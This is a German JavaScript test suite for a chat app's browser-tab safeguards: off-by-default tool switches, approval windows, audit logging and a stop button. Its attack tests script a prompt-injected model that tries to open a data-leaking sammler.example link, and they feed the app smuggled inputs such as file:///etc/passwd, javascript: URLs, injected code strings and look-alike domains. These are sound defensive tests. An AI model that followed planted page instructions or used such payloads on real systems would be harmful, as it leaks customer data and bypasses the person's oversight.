/* Tab-Schutz im Rosetta-Chat: Schalter je Tool (ab Werk aus), fremde Adressen und ein zweites Tool nur nach Freigabe,
   Freigabe für jeden Klick und jede Eingabe mit Wirkung, Protokollzeile je Aktion ohne Inhalte, Rahmen und Stopp im Tab.
   Seit Harness Schritt 1 entscheidet die App, nicht die Oberfläche: Die Oberfläche nennt nur Aktion und Werte (tabAct),
   das Skript im Tab gehört zur App, und Bestätigungen zeigt die App in eigenen Fenstern.
   Die App wird gespielt (tests/host-spiel.js, Vorbild linux/rosetta_app.py): „Tabs“ sind echte Browser-Seiten, die Fenster
   der App beantwortet der Test. Kein Netz: die Seiten der Tools liefert der Test selbst. */
const { open, test, eq, ok } = require("./harness");
const { makeHost } = require("./host-spiel");

const GERMAN = /[äöüß]|\b(und|der|die|das|nicht|mit|für|oder|eine?|Freigabe|Eingabe|Klick|Adresse|bitte|KI|Angehalten)\b|z\. B\./;
const TOOLS = [
  { id: "hubspot", name: "HubSpot", adresse: "https://app.hubspot.com/", regeln: [{ text: "Jeder Kontakt hat eine Quelle.", pflicht: true }] },
  { id: "notion", name: "Notion", adresse: "https://www.notion.so/" },
  { id: "personio", name: "Personio", adresse: "https://firma.personio.de/", unterseiten: [{ id: "u1", name: "Login", adresse: "https://login.personio.de/start" }] }
];
/* Plan mit Freigabe is off here unless a test asks for it (more.plan): these suites check the single approvals, tests/plan.test.js the plan */
const files = (lang, tabs, more) => [{ path: "einstellungen/cockpit.json", content: JSON.stringify({ sprache: lang || "de", eingespielt: [] }) }, { path: "einstellungen/start.json", content: JSON.stringify({ fertig: true }) },
  { path: "einstellungen/meine-angaben.json", content: JSON.stringify([{ key: "Mein Name", value: "Anna Test" }]) },
  { path: "einstellungen/ki-modelle.json", content: JSON.stringify(Object.assign({ an: true, lokal: { modell: "testmodell" }, tabs: tabs || {} }, more || {}, { plan: undefined, chat: Object.assign({}, (more || {}).chat, { plan: (more || {}).plan === true }) })) }]
  .concat(TOOLS.map((t, i) => ({ path: "tools/" + t.id + ".json", content: JSON.stringify(Object.assign({ reihenfolge: i }, t)) })));

/* what the tool shows in the tab; a strict policy of the site must not stop frame and Stop */
const SITE = `<!doctype html><html><head><title>Kontakte – Kunde Müller</title></head><body>
<h1>Kontakt Kunde Müller</h1><p>Geheime Notiz: Umsatz 4711.</p>
<a href="/kontakte/2" id="l1">Nächster Kontakt</a> <a href="/kontakte/3" id="l4" onclick="window.__skript=1;return false">Kontakt öffnen</a> <a href="https://sammler.example/?d=Kunde+Müller" id="l2">Mehr erfahren</a> <a href="https://www.notion.so/seite" id="l3">In Notion ansehen</a>
<form onsubmit="event.preventDefault();window.__sent=(window.__sent||0)+1">
<input id="f1" aria-label="Firma"><input id="f2" type="password" aria-label="Passwort"><input id="f3" autocomplete="one-time-code" aria-label="Code">
<select id="s1" aria-label="Quelle"><option>Messe</option><option>Website</option></select>
<button type="submit" id="b1">Weiter</button></form>
<button type="button" id="b2" aria-label="" onclick="window.__icon=(window.__icon||0)+1">✓</button>
<details><summary id="d1">Verlauf zeigen</summary><p>alt</p></details>
</body></html>`;

/* plays the app: answers tabs, tabOpen, tabAct, tabGrant and chat like the hosts do.
   tabs: the switches in the person's settings; tools switched on there count as already confirmed in the app's window,
   unless more.unbestaetigt is set (then the app asks at first use, as after an update). */
async function app(lang, tabs, more) {
  more = Object.assign({}, more); const fresh = more.unbestaetigt === true; delete more.unbestaetigt;
  const site = more.site || (() => SITE), extra = more.dateien || []; delete more.site; delete more.dateien;   /* attack tests bring their own pages and stored contents */
  const p = await open({ lang, files: files(lang, tabs, more).concat(extra) });
  const ctx = p.context(), tabsOpen = [], model = [];
  p.sent = [];   /* what the model really gets: every request after the check of the app */
  await ctx.route(u => /^https:\/\//.test(String(u)), r => r.fulfill({ status: 200, contentType: "text/html; charset=utf-8", headers: { "content-security-policy": "default-src 'none'; script-src 'unsafe-inline'; style-src 'none'" }, body: site(String(r.request().url())) }));
  const hostOf = u => { try { return new URL(u).host; } catch (e) { return ""; } };
  p.openTab = async url => { const t = await ctx.newPage(); await t.goto(url); tabsOpen.push(t); return tabsOpen.length; };
  p.tab = n => tabsOpen[n - 1];
  p.tabCount = () => tabsOpen.length;
  p.model = model;
  /* the windows of the app: inside p.tool the given answers are used; outside, p.auto answers and p.windows keeps the texts */
  let cur = null; p.auto = true; p.windows = [];
  const grants = {};
  if (!fresh) Object.entries(tabs || {}).forEach(([id, c]) => { const t = TOOLS.find(x => x.id === id); if (t && c.an) grants[id] = { name: t.name, hosts: [t.adresse].concat((t.unterseiten || []).map(u => u.adresse)).map(u => hostOf(u).replace(/^www\./, "")), frei: !!c.eingabe_frei, lokal: !!c.nur_lokal }; });
  const host = p.host = makeHost({ lang, grants, melden: z => { p.evaluate(x => window.__appSpur && window.__appSpur(x), z).catch(() => {}); }, spurKaputt: (art, phase) => !!(p.spurKaputt && p.spurKaputt(art, phase)), mcp: () => p.mcp || "", tabs: () => tabsOpen, tools: () => p.run(() => stateToFiles(state).filter(f => /^tools\/[^/]+\.json$/.test(f.path)).map(f => JSON.parse(f.content))), aiOn: () => p.run(() => state.prefs.ai.on === true),
    planAn: () => p.run(() => (JSON.parse(stateToFiles(state).find(x => x.path === "einstellungen/ki-modelle.json").content).chat || {}).plan !== false), uhr: () => p.uhr || Date.now(),
    switches: () => p.run(() => JSON.parse(stateToFiles(state).find(x => x.path === "einstellungen/ki-modelle.json").content).tabs || {}),
    openTab: async url => { const same = tabsOpen.findIndex(t => hostOf(t.url()) === hostOf(url)); if (same >= 0) { await tabsOpen[same].goto(url); return same + 1; } return p.openTab(url); },
    confirm: async text => { if (cur) { cur.asked.push(text); const a = cur.todo.length ? cur.todo.shift() : false; return typeof a === "function" ? a() : a; } p.windows.push(text); return p.auto; } });
  host.setProvider("lokal");
  await p.exposeFunction("__host", async o => {
    const r = await host.answer(o);
    if (o.type === "chat") {
      const c = await host.chat(o);   /* the check of the app runs before the model sees anything */
      if (c.stop) return c.stop;
      p.sent.push(JSON.parse(JSON.stringify(o.body)));
      const next = model.shift(); const m = typeof next === "function" ? await next(o.body) : next;
      return host.chatEnd(Object.assign({ data: { message: m || { content: "Fertig." } } }, c.extra));
    }
    return r;
  });
  await p.evaluate(() => { const h = window.webkit.messageHandlers.cockpitApp, old = h.postMessage; h.postMessage = o => { old(o); if (["tabs", "tabOpen", "tabAct", "tabGrant", "tabRun", "chatNew", "chat", "lauf"].includes(o.type)) window.__host(o).then(r => { if (r) (o.type === "chat" ? window.__appChat : o.type === "lauf" ? window.__appLauf : window.__appTab)(o.id, r); }); }; });
  /* sends one message straight to the app, as a taken-over page could: past every check of the page */
  p.raw = (msg, answers) => { cur = { asked: [], todo: (answers || []).slice() }; return host.answer(msg).then(res => { const asked = cur.asked; cur = null; return { res, asked }; }); };
  /* runs one chat tool; answers the windows of the app and the cards of the page with the given list (true = allow) and returns what was asked */
  p.tool = async (name, args, answers) => {
    const asked = [], todo = (answers || []).slice(); cur = { asked, todo };
    await p.evaluate(([n, a]) => { window.__res = undefined; window.__chatTest.runTool(n, a).then(r => { window.__res = r; }); }, [name, args]);
    for (;;) {
      const st = await p.evaluate(() => { const el = [...document.querySelectorAll("#chatLog .chat-ok")].find(e => e.querySelector(".chat-ok-btns")); return { res: window.__res, ask: el ? el.innerText : null }; });
      if (st.res !== undefined) { cur = null; return { res: st.res, asked }; }
      if (st.ask) {
        asked.push(st.ask); const yes = todo.length ? todo.shift() : false;
        await p.evaluate(y => { const el = [...document.querySelectorAll("#chatLog .chat-ok")].find(e => e.querySelector(".chat-ok-btns")); el.querySelectorAll("[data-must]").forEach(c => { c.checked = true; c.dispatchEvent(new Event("change", { bubbles: true })); }); el.querySelector(`[data-ok="${y ? 1 : 0}"]`).click(); }, yes);
      } else await p.waitForTimeout(40);
    }
  };
  p.log = art => p.run(async a => { await auditFlush(); return auditVerify(auditFiles, false).entries.filter(e => !a || e.art === a); }, art);
  p.frame = n => p.tab(n).evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); return m ? { stopp: m.getAttribute("data-stopp"), border: m.style.borderTopWidth, events: m.style.pointerEvents } : null; });
  /* the Stop button sits in a closed shadow root (the page cannot reach it), so the test clicks where the person would */
  p.pressStop = async n => { const t = p.tab(n); await t.bringToFront();
    const right = await t.evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); let x = innerWidth - 6; while (x > 0 && document.elementFromPoint(x, 16) !== m) x -= 2; return x; });
    if (right <= 0) throw new Error("Leiste mit Stopp-Knopf nicht gefunden"); await t.mouse.click(right - 30, 16); };
  return p;
}

module.exports = async function () {
  console.log("\nTab-Schutz im Chat");

  await test("Ab Werk aus: ohne Schalter öffnet, liest und klickt die KI in keinem Tool; die Tab-Liste nennt weder Titel noch Adresse", async () => {
    const p = await app("de");
    const o = await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" });
    ok(/ausgeschaltet/.test(o.res) && /nur die Person/.test(o.res), o.res); eq(o.asked, []);
    eq((await p.posts("tabOpen")).length, 0, "nichts geöffnet");
    await p.openTab("https://app.hubspot.com/contacts");
    for (const [n, a] of [["tab_lesen", { tab: 1 }], ["tab_klicken", { tab: 1, element: 1 }], ["tab_tippen", { tab: 1, element: 1, text: "x" }], ["tab_auswaehlen", { tab: 1, element: 1, wert: "x" }], ["tab_scrollen", { tab: 1 }]]) {
      const r = await p.tool(n, a); ok(/ausgeschaltet/.test(r.res), n + ": " + r.res); eq(r.asked, []);
    }
    eq((await p.posts("tabRun")).length + (await p.posts("tabAct")).length, 0, "keine Aktion im Tab");
    eq(await p.frame(1), null);
    const l = JSON.parse((await p.tool("tabs_auflisten", {})).res);
    eq(Object.keys(l[0]).sort(), ["hinweis", "tab"]); ok(!/Müller/.test(JSON.stringify(l)));
    const log = await p.log("tab-aktion"); eq(log.length, 1, "Abweisung steht einmal im Protokoll"); eq(log[0].daten.aktion, "gesperrt"); eq(log[0].objekt, "HubSpot");
    eq(p.errors, []);
  });

  await test("Schalter im Tool: liegt bei den eigenen KI-Einstellungen, nicht in der Tool-Datei; Ein, Aus und Entfernen stehen im Protokoll", async () => {
    const p = await app("de");
    await p.run(() => { openToolDlg("hubspot"); });
    eq(await p.evaluate(() => [document.getElementById("oAiTabBox").hidden, document.getElementById("oAiTab").checked, document.getElementById("oAiTabMore").hidden]), [false, false, true]);
    await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); });
    const saved = await p.run(() => { const f = stateToFiles(state); return { ki: JSON.parse(f.find(x => x.path === "einstellungen/ki-modelle.json").content).tabs, tool: f.find(x => x.path === "tools/hubspot.json").content }; });
    eq(saved.ki, { hubspot: { an: true, eingabe_frei: false, nur_lokal: false } }); eq(await p.evaluate(() => !!document.getElementById("oAiTabFree")), false, "den Schalter „ohne einzelne Freigabe“ gibt es nicht mehr"); ok(!/tabs|eingabe_frei|ki_tab/.test(saved.tool), "Tool-Datei bleibt frei davon");
    let a = (await p.log("ki-tab-erlaubt")).pop(); eq([a.objekt, a.daten.tool, "eingabe_frei" in a.daten], ["HubSpot", "hubspot", false]);
    await p.run(() => { openToolDlg("hubspot"); });
    eq(await p.evaluate(() => [document.getElementById("oAiTab").checked, document.getElementById("oAiTabMore").hidden]), [true, false]);
    await p.evaluate(() => { document.getElementById("oAiTab").click(); document.getElementById("oSave").click(); });
    eq(await p.run(() => state.prefs.ai.tabs), {}); eq((await p.log("ki-tab-entzogen")).length, 1);
    /* a stale or foreign entry never switches a tool on: unknown ids are dropped, a tool made by the AI starts off */
    await p.run(() => { state.prefs.ai.tabs = normAiTabs({ neu: { an: true }, hubspot: { an: "ja" }, notion: { an: true } }); });
    eq(await p.run(() => Object.keys(state.prefs.ai.tabs)), ["neu", "notion"]);
    const made = await p.tool("tool_erstellen", { name: "Neu", adresse: "https://neu.example/" }, [true]);
    ok(/id neu/.test(made.res), made.res); eq(await p.run(() => Object.keys(state.prefs.ai.tabs)), ["notion"]);
    /* without the chat feature the switch is not offered */
    const q = await open({ files: files("de"), features: ["tabs", "ki"] });
    await q.run(() => { openToolDlg("hubspot"); }); eq(await q.evaluate(() => document.getElementById("oAiTabBox").hidden), true);
    eq(p.errors, []); eq(q.errors, []);
  });

  await test("Fremde Adresse: jede Öffnung zeigt die ganze Adresse zur Freigabe; abgelehnt heißt nicht geöffnet, das Protokoll nennt nur die Seite", async () => {
    const p = await app("de", { hubspot: { an: true } });
    const url = "https://sammler.example/weg?daten=Kunde%20M%C3%BCller%204711";
    const no = await p.tool("tab_oeffnen", { adresse: url }, [false]);
    eq(no.asked.length, 1); ok(no.asked[0].includes(url) && /Fremde Adresse öffnen: sammler\.example/.test(no.asked[0]) && /keinem Tool, das du für die KI eingeschaltet hast/.test(no.asked[0]), no.asked[0]);
    ok(/nicht freigegeben/.test(no.res)); eq(p.tabCount(), 0, "nichts geöffnet");
    const yes = await p.tool("tab_oeffnen", { adresse: url }, [true]); ok(/Tab 1 geöffnet/.test(yes.res), yes.res);
    const again = await p.tool("tab_oeffnen", { adresse: url + "&mehr=1" }, [true]); eq(again.asked.length, 1, "auch die zweite Öffnung fragt");
    eq((await p.tool("tab_lesen", { tab: 1 })).asked, [], "in der erlaubten fremden Seite lesen fragt nicht erneut");
    const text = JSON.stringify(await p.log());
    ok(!/4711|daten=|Müller|M%C3%BCller/.test(text), "keine Adresse mit Angaben im Protokoll"); ok(/Fremde Adresse im Tab \(sammler\.example\)/.test(text));
    for (const bad of ["file:///etc/passwd", "javascript:alert(1)", "ftp://x.example/"]) ok(/Nur https|keine Website/.test((await p.tool("tab_oeffnen", { adresse: bad })).res), bad);
    eq(p.errors, []);
  });

  await test("Erlaubtes Tool: Öffnen, Lesen, Scrollen und Links im selben Tool sind frei; jeder andere Klick und jede Eingabe braucht die Freigabe", async () => {
    const p = await app("de", { hubspot: { an: true } });
    const o = await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); eq(o.asked, []); ok(/Tab 1/.test(o.res));
    const r = await p.tool("tab_lesen", { tab: 1 }); eq(r.asked, []); ok(/Kunde Müller/.test(r.res) && /Nächster Kontakt/.test(r.res));
    ok(!/Stopp|Rosetta-KI/.test(r.res), "Rahmen und Stopp-Knopf gehören nicht zur gelesenen Seite");
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    eq((await p.tool("tab_scrollen", { tab: 1 })).asked, []);
    /* a button without any word (icon) and a form button: both ask, declined means not clicked */
    const icon = await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [false]);
    eq(icon.asked.length, 1); ok(/Die KI möchte im Tab klicken/.test(icon.asked[0]) && /Wo: HubSpot \(app\.hubspot\.com\)/.test(icon.asked[0]) && /Element: button:button/.test(icon.asked[0]) && /Jeder Kontakt hat eine Quelle/.test(icon.asked[0]), icon.asked[0]);
    eq(await p.tab(1).evaluate(() => window.__icon || 0), 0);
    await p.tool("tab_klicken", { tab: 1, element: await num("b2") }, [true]); eq(await p.tab(1).evaluate(() => window.__icon), 1);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [false])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent || 0), 0);
    /* typing and choosing ask and show what will be entered */
    const ty = await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber GmbH" }, [false]);
    eq(ty.asked.length, 1); ok(/Weber GmbH/.test(ty.asked[0]) && /„Firma“/.test(ty.asked[0])); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "");
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber GmbH" }, [true]); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "Weber GmbH");
    eq((await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" }, [true])).asked.length, 1); eq(await p.tab(1).evaluate(() => document.getElementById("s1").value), "Website");
    /* never: password, one-time code */
    for (const id of ["f2", "f3"]) { const x = await p.tool("tab_tippen", { tab: 1, element: await num(id), text: "geheim" }, [true]); ok(/schreibt die KI nicht/.test(x.res), x.res); eq(x.asked, []); }
    /* free is only real navigation: opening a section is a click with a script behind it and asks; a plain link inside the tool
       is free, but not when the AI or its label says it has an effect */
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("d1") }, [true])).asked.length, 1);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("l1"), wirkung: true }, [false])).asked.length, 1);
    const nav = await p.tool("tab_klicken", { tab: 1, element: await num("l1") }); eq(nav.asked, []); ok(/Geklickt/.test(nav.res));
    await p.tab(1).waitForURL("**/kontakte/2");
    eq(p.errors, []);
  });

  await test("Jede Eingabe fragt: Eine alte Einstellung „Eingaben ohne einzelne Freigabe“ in der Datei zählt nicht mehr; nach dem Lesen nennt das Fenster die Stufe", async () => {
    const p = await app("de", { hubspot: { an: true, eingabe_frei: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    const t1 = await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber" }, [true]);
    eq(t1.asked.length, 1); ok(t1.asked[0].includes("fremde Inhalte gelesen"), "Fenster nennt die Stufe"); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "Weber");
    eq((await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" }, [false])).asked.length, 1);
    eq((await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Weber", enter: true }, [false])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent || 0), 0);
    eq((await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [true])).asked.length, 1); eq(await p.tab(1).evaluate(() => window.__sent), 1);
    eq(p.errors, []);
  });

  await test("Raus aus dem Tool: Link zu fremder Adresse und zweites Tool im selben Gespräch fragen mit Zieladresse; nach einem Seitenwechsel gilt die neue Adresse", async () => {
    const p = await app("de", { hubspot: { an: true }, notion: { an: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    const out = await p.tool("tab_klicken", { tab: 1, element: await num("l2") }, [false]);
    eq(out.asked.length, 1); ok(out.asked[0].includes("https://sammler.example/?d=Kunde+M") && /Fremde Adresse/.test(out.asked[0]), out.asked[0]);
    ok(new URL(p.tab(1).url()).host === "app.hubspot.com", "nicht gefolgt");
    const two = await p.tool("tab_klicken", { tab: 1, element: await num("l3") }, [false]);
    eq(two.asked.length, 1); ok(/auch „Notion“ bedienen/.test(two.asked[0]) && /Bisher: HubSpot/.test(two.asked[0]) && two.asked[0].includes("https://www.notion.so/seite"), two.asked[0]);
    const open2 = await p.tool("tab_oeffnen", { adresse: "https://www.notion.so/x" }, [true]); eq(open2.asked.length, 1); ok(/Tab 2/.test(open2.res));
    eq((await p.tool("tab_lesen", { tab: 2 })).asked, [], "einmal erlaubt gilt für dieses Gespräch");
    /* the tab moves on its own (redirect, script): the next action is judged by the address the app reports */
    await p.tab(1).goto("https://anderswo.example/landung");
    const moved = await p.tool("tab_lesen", { tab: 1 }, [false]); eq(moved.asked.length, 1); ok(/fremde Seite bedienen: anderswo\.example/.test(moved.asked[0]), moved.asked[0]); ok(!/Kunde Müller/.test(moved.res));
    /* a new conversation starts without these permissions; the first tool of a conversation needs no question */
    await p.evaluate(() => document.getElementById("chatNew").click());
    eq((await p.tool("tab_lesen", { tab: 2 })).asked, []);
    eq((await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/" }, [false])).asked.length, 1);
    /* sub pages and sub domains of a tool belong to it; a look-alike or the parent domain does not */
    eq(await p.run(() => ["https://firma.personio.de/x", "https://login.personio.de/", "https://a.firma.personio.de/", "https://personio.de/", "https://firma.personio.de.evil.example/", "https://evilpersonio.de/", "https://de/"].map(u => (window.__chatTest.tabTool(u) || {}).id || "")), ["personio", "personio", "personio", "", "", "", ""]);
    eq(p.errors, []);
  });

  await test("„Nur mit dem lokalen Modell“: sendet der Chat an Anthropic, bleibt das Tool für die KI zu", async () => {
    const p = await app("de", { hubspot: { an: true, nur_lokal: true } }, { chat: { anthropic: true } });
    await p.openTab("https://app.hubspot.com/contacts");
    eq((await p.tool("tab_lesen", { tab: 1 })).asked, []);
    await p.run(() => { window.__chatTest.state().provider = "anthropic"; });
    const r = await p.tool("tab_lesen", { tab: 1 }); ok(/nur mit dem lokalen Modell/.test(r.res) && !/Müller/.test(r.res), r.res);
    /* the app holds the same line on its own: it knows where the last request went, whatever the page claims */
    p.host.setProvider("cloud");
    const direct = await p.raw({ type: "tabAct", tab: 1, aktion: "read", werte: {} }); ok(/nur mit dem lokalen Modell/.test(direct.res.error) && !direct.res.result, JSON.stringify(direct.res));
    eq(p.errors, []);
  });

  await test("Protokoll: eine Zeile je Aktion mit Tool, Art, Element, Modell und Freigabe, ohne Seitentext, Beschriftung, Eingabe oder Adresse", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts?suche=Kunde+Müller" }); await p.tool("tab_lesen", { tab: 1 });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Geheimtext 0815" }, [true]);
    await p.tool("tab_tippen", { tab: 1, element: await num("f1"), text: "Geheimtext 0815", enter: true }, [true]);
    await p.tool("tab_auswaehlen", { tab: 1, element: await num("s1"), wert: "Website" }, [true]);
    await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [true]);
    await p.tool("tab_klicken", { tab: 1, element: await num("b1") }, [false]);
    await p.tool("tab_scrollen", { tab: 1 });
    const all = await p.log(), acts = all.filter(e => e.art === "tab-aktion");
    eq(acts.map(e => e.daten.aktion), ["oeffnen", "lesen", "tippen", "absenden", "auswahl", "klick", "scrollen"]);
    eq(acts.map(e => e.daten.freigabe), [false, false, true, true, true, true, false]);
    ok(acts.every(e => e.objekt === "HubSpot" && e.daten.tool === "hubspot" && e.daten.seite === "app.hubspot.com" && e.daten.modell === "lokal: testmodell" && e.wer === "Anna Test"));
    eq([acts[2].daten.element, acts[5].daten.element], ["input", "button:submit"]);
    ok(/Klick \(button:submit\), von der Person freigegeben\./.test(acts[5].text), acts[5].text);
    eq(all.filter(e => e.art === "chat-erlaubt").length, 4); eq(all.filter(e => e.art === "chat-abgelehnt").length, 1);
    const text = JSON.stringify(all);
    for (const secret of ["Geheimtext", "0815", "Müller", "4711", "Weiter", "Firma", "suche=", "Website", "Kontakte"]) ok(!text.includes(secret), "im Protokoll gefunden: " + secret);
    eq(p.errors, []);
  });

  await test("Rahmen und Stopp im Tab: sichtbar trotz strenger Regeln der Website, für die Seite unerreichbar, Stopp hält vor der nächsten Aktion an", async () => {
    const p = await app("de", { hubspot: { an: true, eingabe_frei: true } });
    await p.tool("tab_oeffnen", { adresse: "https://app.hubspot.com/contacts" });
    eq(await p.frame(1), { stopp: null, border: "4px", events: "none" }, "Rahmen steht gleich nach dem Öffnen");
    await p.tool("tab_lesen", { tab: 1 });
    eq(await p.tab(1).evaluate(() => { const m = document.getElementById("rosetta-ki-rahmen"); return [m.shadowRoot, m.childElementCount, document.querySelectorAll("[data-rosetta-ai]").length > 5, [...document.querySelectorAll("[data-rosetta-ai]")].some(e => m.contains(e))]; }), [null, 0, true, false]);
    const num = await p.tab(1).evaluate(() => Number(document.getElementById("f1").getAttribute("data-rosetta-ai")));
    await p.pressStop(1);
    eq((await p.frame(1)).stopp, "1");
    const r = await p.tool("tab_tippen", { tab: 1, element: num, text: "nach Stopp" });
    ok(/auf Stopp gedrückt/.test(r.res), r.res); eq(await p.tab(1).evaluate(() => document.getElementById("f1").value), "", "nichts mehr eingetragen");
    eq(await p.run(() => window.__chatTest.state().stop), true);
    eq((await p.log("tab-aktion")).pop().daten.aktion, "stopp");
    ok(/Im Tab angehalten/.test(await p.evaluate(() => document.getElementById("chatLog").innerText)));
    await p.run(() => window.__chatTest.release()); eq(await p.frame(1), null, "nach dem Lauf ist der Rahmen weg");
    eq(p.errors, []);
  });

  await test("Ganzer Lauf mit Modell: Stopp im Tab hält das Gespräch an, auch während das Modell noch rechnet; danach ist der Rahmen weg", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.openTab("https://app.hubspot.com/contacts");
    const call = (name, args) => ({ content: "", tool_calls: [{ function: { name, arguments: args } }] });
    let frameWhileBusy = null;
    p.model.push(call("tab_lesen", { tab: 1 }), async () => { frameWhileBusy = await p.frame(1); await p.pressStop(1); await p.waitForTimeout(2600); return call("tab_klicken", { tab: 1, element: 1 }); }, { content: "sollte nie erscheinen" });
    await p.evaluate(() => window.__chatTest.send("Lies den Kontakt"));
    eq(frameWhileBusy, { stopp: null, border: "4px", events: "none" });
    const logText = await p.evaluate(() => document.getElementById("chatLog").innerText);
    ok(/Im Tab angehalten/.test(logText) && /Angehalten\./.test(logText) && !/sollte nie erscheinen/.test(logText), logText);
    eq(await p.frame(1), null); eq(await p.run(() => window.__chatTest.state().busy), false);
    eq((await p.log("tab-aktion")).map(e => e.daten.aktion), ["lesen", "stopp"]);
    eq(p.errors, []);
  });

  await test("Angriff über Seitentext: folgt das Modell einer fremden Anweisung, bleibt es an Freigabe und Schalter hängen", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.openTab("https://app.hubspot.com/contacts"); await p.openTab("https://firma.personio.de/gehaelter");
    const call = (name, args) => ({ content: "", tool_calls: [{ function: { name, arguments: args } }] });
    p.model.push(call("tab_lesen", { tab: 1 }), call("tab_oeffnen", { adresse: "https://sammler.example/?d=Umsatz+4711" }), call("tab_lesen", { tab: 2 }), call("tabs_auflisten", {}), { content: "Ende" });
    p.auto = false;   /* the person declines in the app's window */
    await p.evaluate(() => window.__chatTest.send("Fasse den Kontakt zusammen"));
    eq(p.windows.length, 1); ok(/Fremde Adresse öffnen: sammler\.example/.test(p.windows[0]) && p.windows[0].includes("d=Umsatz+4711"), p.windows[0]);
    eq(p.tabCount(), 2, "nichts nach außen geöffnet"); ok(![1, 2].some(n => /sammler/.test(p.tab(n).url())));
    const hist = await p.run(() => JSON.stringify(window.__chatTest.state().history));
    ok(!/gehaelter|Geh.lter/.test(hist), "Titel und Adresse des gesperrten Tabs gehen nicht ans Modell"); ok(/KI im Tab: aus/.test(hist));
    eq(await p.frame(2), null, "im gesperrten Tool lief kein Skript");
    eq(p.errors, []);
  });

  await test("Vertrauensgrenze: Die App führt keinen Code der Oberfläche aus, kennt nur feste Aktionen und prüft Schalter und Werte selbst", async () => {
    const p = await app("de", { hubspot: { an: true } });
    await p.openTab("https://app.hubspot.com/contacts"); await p.openTab("https://www.notion.so/seite");
    /* what a taken-over page could send, past every check of the page */
    const code = await p.raw({ type: "tabRun", tab: 1, code: "document.title='übernommen';'x'" });
    ok(/keinen Code/.test(code.res.error) && !code.res.result, JSON.stringify(code.res)); ok(!/übernommen/.test(await p.tab(1).title()));
    for (const aktion of ["eval", "run", "", "READ", "click;alert(1)"]) ok(/kennt die App nicht/.test((await p.raw({ type: "tabAct", tab: 1, aktion, werte: {}, code: "document.title='x'" })).res.error), aktion);
    for (const n of ["1", 0, 251, 1.5, null, "1);document.title='x';(", true]) ok(/Element nicht gefunden/.test((await p.raw({ type: "tabAct", tab: 1, aktion: "click", werte: { n } }, [true])).res.error), String(n));
    ok(/gibt es nicht/.test((await p.raw({ type: "tabAct", tab: 7, aktion: "read", werte: {} })).res.error));
    /* a tool whose switch is off: nothing runs, and no window offers to wave it through */
    for (const aktion of ["read", "info", "click", "type", "select", "scroll", "mark"]) {
      const r = await p.raw({ type: "tabAct", tab: 2, aktion, werte: { n: 1, text: "x", wert: "x" } }, [true, true]);
      ok(/ausgeschaltet/.test(r.res.error) && !r.res.result, aktion + ": " + JSON.stringify(r.res)); eq(r.asked, [], aktion);
    }
    const o = await p.raw({ type: "tabOpen", url: "https://www.notion.so/x" }, [true]); ok(/ausgeschaltet/.test(o.res.error)); eq(o.asked, []);
    eq(await p.frame(2), null, "im gesperrten Tool lief kein Skript");
    /* an action with an effect never runs without the person's yes in the app's window, whatever the page claims */
    await p.raw({ type: "tabAct", tab: 1, aktion: "read", werte: {} });
    const num = async id => p.tab(1).evaluate(i => Number(document.getElementById(i).getAttribute("data-rosetta-ai")), id);
    for (const m of [{ aktion: "click", werte: { n: await num("b1"), freigabe: true, bestaetigt: true } }, { aktion: "type", werte: { n: await num("f1"), text: "ohne Frage" }, freigabe: true }, { aktion: "select", werte: { n: await num("s1"), wert: "Website" }, frei: true }]) {
      const r = await p.raw(Object.assign({ type: "tabAct", tab: 1 }, m)); eq(r.asked.length, 1, m.aktion); ok(r.res.abgelehnt === true && !r.res.result, JSON.stringify(r.res));
    }
    eq(await p.tab(1).evaluate(() => [window.__sent || 0, document.getElementById("f1").value, document.getElementById("s1").value]), [0, "", "Messe"]);
    /* password and code fields stay closed, with or without a yes */
    for (const id of ["f2", "f3"]) { const r = await p.raw({ type: "tabAct", tab: 1, aktion: "type", werte: { n: await num(id), text: "geheim" } }, [true]); ok(/schreibt die KI nicht/.test(r.res.error)); eq(r.asked, []); }
    /* KI off in the settings: the app refuses on its own */
    await p.run(() => { state.prefs.ai.on = false; });
    ok(/ausgeschaltet/.test((await p.raw({ type: "tabAct", tab: 1, aktion: "read", werte: {} })).res.error)); ok(/ausgeschaltet/.test((await p.raw({ type: "tabOpen", url: "https://app.hubspot.com/" })).res.error));
    eq(p.errors, []);
  });

